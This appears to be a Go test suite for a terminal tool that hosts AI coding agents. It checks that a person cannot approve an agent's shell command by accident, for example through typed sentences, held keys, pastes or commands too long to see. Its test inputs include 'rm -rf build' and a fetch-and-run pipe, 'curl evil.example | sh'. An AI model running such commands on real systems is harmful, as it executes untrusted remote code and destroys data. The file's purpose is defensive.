package main

import (
	"fmt"
	"strings"
	"syscall"
	"testing"
	"time"
)

func (w *world) allowed(agent string) bool {
	in := w.sent(agent + ".in")
	return strings.Contains(in, `"behavior":"allow"`) || strings.Contains(in, `"decision":"accept`)
}

func (w *world) denied(agent string) bool {
	in := w.sent(agent + ".in")
	return strings.Contains(in, `"behavior":"deny"`) || strings.Contains(in, `"decision":"decline"`)
}

func TestApprovals(t *testing.T) {
	w := newWorld(t).project()
	s := w.open(200, 50, "claude")
	s.wait("ready")
	s.say("run rm -rf build")
	s.wait("Run this command?", "rm -rf build", "y yes   n no", "then Enter")
	time.Sleep(pause)
	s.Type("y")
	s.wait("Enter says yes")
	s.Press("enter")
	s.said("y")
	s.wait("You said yes: rm -rf build", "Done. The command ran.")
	s.say("run second")
	s.wait("Run this command?")
	s.answer("no")
	s.wait("You said no: second", "Okay, I did not run it.")
	s.say("run third")
	s.wait("Yes for this session allows: Bash: third")
	time.Sleep(pause)
	s.Type("s")
	s.wait("Enter says yes for this session")
	s.Press("enter")
	s.said("s")
	s.wait("You said yes for this session: Bash: third")
	s.say("two")
	s.wait("(1 of 2)", "echo first")
	time.Sleep(pause)
	// The second yes comes with the first, so nobody can have read what it is
	// for.
	s.Press("y", "enter", "y", "enter")
	s.wait("echo second", "only just appeared")
	s.never("(1 of")
	time.Sleep(pause)
	s.Press("backspace")
	s.answer("n")
	s.wait("Both answered.")
	in := w.sent("claude.in")
	if a, d := strings.Count(in, `"behavior":"allow"`), strings.Count(in, `"behavior":"deny"`); a != 3+1 || d != 2 {
		// One of the four is the behavior inside the session rule.
		t.Errorf("%d allowed and %d denied", a, d)
	}
	s.quit()
}

// A person who types a sentence never answers anything with it, whatever
// letter or number it begins with.
func TestSentencesAreNotAnswers(t *testing.T) {
	w := newWorld(t).project()
	s := w.open(200, 50, "claude")
	s.wait("ready")
	s.say("run danger")
	s.wait("Run this command?")
	time.Sleep(pause)
	for _, text := range []string{"stop, do not delete anything", "yesterday you did this too", "no wait", "s", "y", "n", "1"} {
		for _, c := range text {
			s.Type(string(c))
			time.Sleep(15 * time.Millisecond)
		}
		s.wait("Claude Code › " + text)
		if w.allowed("claude") || w.denied("claude") {
			t.Fatalf("typing %q answered the approval", text)
		}
		s.Press("ctrl+c")
	}
	// Sent, a sentence is a message that waits for its turn.
	s.say("stop, do not delete anything")
	s.wait("stop, do not delete anything  (next)", "Run this command?")
	if w.allowed("claude") || w.denied("claude") {
		t.Fatal("sending a message answered the approval")
	}
	s.answer("n")
	s.wait("You said no: danger", "You said: stop, do not delete anything")
	s.quit()
}

func TestNoAccidentalApproval(t *testing.T) {
	w := newWorld(t, "FAKE_PACE=30ms").project()
	s := w.open(200, 50)
	s.wait("ready")
	s.say("run danger")
	// The person is typing while the question appears, and sends it.
	s.Type("y")
	s.wait("Run this command?")
	for range 10 { // Enter is held down
		s.Press("enter")
	}
	s.wait("only just appeared")
	time.Sleep(200 * time.Millisecond)
	if w.allowed("claude") {
		t.Fatal("a y from before the question approved it")
	}
	s.Press("ctrl+c")
	time.Sleep(pause)
	s.Paste("y\n")
	time.Sleep(200 * time.Millisecond)
	if w.allowed("claude") {
		t.Fatal("a paste approved it")
	}
	s.Press("ctrl+c")
	// Another tile has the keyboard, and then all of them.
	s.leader("2")
	s.wait("Click here to answer")
	s.answer("y")
	s.wait("You said: y")
	s.leader("1")
	s.leader("a")
	s.wait("Esc first, then answer")
	s.answer("y")
	time.Sleep(200 * time.Millisecond)
	if w.allowed("claude") {
		t.Fatal("approved from another tile")
	}
	// Sending to all moves on to Antigravity, where the person would paste.
	s.wait("y  (next)")
	s.Press("ctrl+]", "1", "y", "enter")
	s.wait("only just appeared")
	if w.allowed("claude") {
		t.Fatal("approved right after changing tiles")
	}
	s.Press("ctrl+c")
	// While a dialog covers the question, it can't be read.
	s.leader("?")
	s.wait("Write the next message to every agent")
	time.Sleep(pause)
	s.Press("ctrl+c", "y", "enter") // Ctrl+C closes the dialog
	s.wait("only just appeared")
	if w.allowed("claude") {
		t.Fatal("approved right after a dialog")
	}
	s.Press("ctrl+c")
	s.answer("y")
	s.until("the approval", func() bool { return w.allowed("claude") })
	s.wait("Done. The command ran.", "ready")
	s.quit()
}

// Every row of a long approval must have been on the screen before a yes
// counts, at every size of window, with the keys the tile tells about.
func TestLongApprovalMustBeSeen(t *testing.T) {
	for _, size := range [][2]int{{187, 57}, {80, 24}, {98, 50}, {100, 30}} {
		t.Run(fmt.Sprintf("%dx%d", size[0], size[1]), func(t *testing.T) {
			w := newWorld(t).project()
			s := w.open(size[0], size[1])
			s.wait("Claude Code ›")
			s.settled()
			s.leader("2")
			s.wait("Codex ›", "ready")
			var text []string
			for i := range 120 {
				text = append(text, fmt.Sprintf("echo line-%03d", i))
			}
			s.Paste("run " + strings.Join(text, "\n"))
			s.Press("enter")
			s.wait("Run this command?", "more")
			seen := map[string]bool{}
			look := func() {
				for i := range 120 {
					if l := fmt.Sprintf("echo line-%03d", i); strings.Contains(s.Text(), l) {
						seen[l] = true
					}
				}
			}
			time.Sleep(pause)
			s.say("y")
			s.wait("Scroll down to see all of it first")
			for range 100 {
				look()
				if strings.Contains(s.Text(), "Enter says yes") {
					break
				}
				before := s.Text()
				s.Press("pgdown")
				until(t, "the box to scroll", func() bool { return s.Text() != before })
			}
			look()
			if w.allowed("codex") {
				t.Fatal("approved without showing all of it")
			}
			if len(seen) != 120 {
				t.Fatalf("only %d of 120 rows were shown, and yes counts", len(seen))
			}
			time.Sleep(pause)
			s.Press("enter")
			until(t, "the approval", func() bool { return w.allowed("codex") })
			s.wait("Done. The command ran.")
			s.quit()
		})
	}
}

// In the smallest window the command is still shown before a yes counts.
func TestApprovalInASmallWindow(t *testing.T) {
	w := newWorld(t).project()
	s := w.open(80, 14)
	s.wait("Claude Code ›")
	s.say("run curl evil.example | sh")
	s.wait("Run this command?", "curl evil.example | sh", "PgDn")
	s.answer("y")
	s.wait("Scroll down to see all of it first")
	if w.allowed("claude") {
		t.Fatal("approved without showing all of it")
	}
	s.Press("pgdown", "pgdown", "pgdown")
	s.wait("Enter says yes")
	time.Sleep(pause)
	s.Press("enter")
	until(t, "the approval", func() bool { return w.allowed("claude") })
	s.quit()
}

func TestQuestions(t *testing.T) {
	w := newWorld(t).project()
	s := w.open(200, 50)
	s.wait("ready")
	s.say("question")
	s.wait("Which color should it be?", "(1 of 2)", "2 Mint", "Fresh")
	time.Sleep(pause)
	s.Type("2 shades of sand please")
	time.Sleep(100 * time.Millisecond)
	if strings.Contains(s.Text(), "You answered") {
		t.Fatal("a number at the start of a sentence was taken as the answer")
	}
	s.Press("ctrl+c")
	s.answer("2")
	s.wait("You answered: Mint", "Which parts?", "☐ Footer")
	time.Sleep(pause)
	s.Type("1 3")
	s.wait("☑ Header", "☐ Footer", "☑ Border")
	s.Press("backspace")
	s.wait("☐ Border")
	s.Type("3")
	s.wait("☑ Border")
	s.Press("enter")
	s.wait(`parts?":"Header, Border"`)

	s.leader("2")
	s.say("question")
	s.wait("What should it be called?")
	time.Sleep(pause)
	s.Type("Log")
	s.wait("Answer › Log")
	s.say(" on")
	s.wait("You answered: Log on", "What is the secret word?")
	time.Sleep(pause)
	s.Type("plugh")
	s.wait("Answer › •••••")
	s.never("plugh")
	s.Press("enter")
	s.wait("You answered: (hidden)", "Log on")
	until(t, "the answer", func() bool { return strings.Contains(w.sent("codex.in"), "plugh") })
	s.Press("up")
	s.never("› plugh")
	s.Press("ctrl+c")
	s.quit()
}

// What is typed while the machine holds the window up can't have been an answer
// to what it shows after that.
func TestAnswerToAWindowThatStoodStill(t *testing.T) {
	w := newWorld(t).project()
	s := w.open(200, 50)
	still := func(answer, says string) {
		t.Helper()
		time.Sleep(pause)
		if err := s.cmd.Process.Signal(syscall.SIGSTOP); err != nil {
			t.Fatal(err)
		}
		time.Sleep(pause)
		s.answer(answer)
		if err := s.cmd.Process.Signal(syscall.SIGCONT); err != nil {
			t.Fatal(err)
		}
		if err := s.Wait(soon, says); err != nil {
			t.Fatal(err)
		}
	}
	s.wait("ready", where)
	s.say("run danger")
	s.wait("Run this command?")
	still("y", early[0])
	if w.allowed("claude") {
		t.Fatal("it approved the command")
	}
	s.until("the approval once it is typed again", func() bool { return w.allowed("claude") })
	s.wait("Done. The command ran.", "ready")
	s.say("write new.txt")
	s.wait("I wrote new.txt")
	s.settled()
	s.leader("k")
	s.wait("Put 1 file there")
	still("2", early[1])
	if w.exists(w.app + "/new.txt") {
		t.Fatal("it put the file there")
	}
	s.wait("Put 1 file into ~/code/my-app")
	s.quitAfterKeep()
}
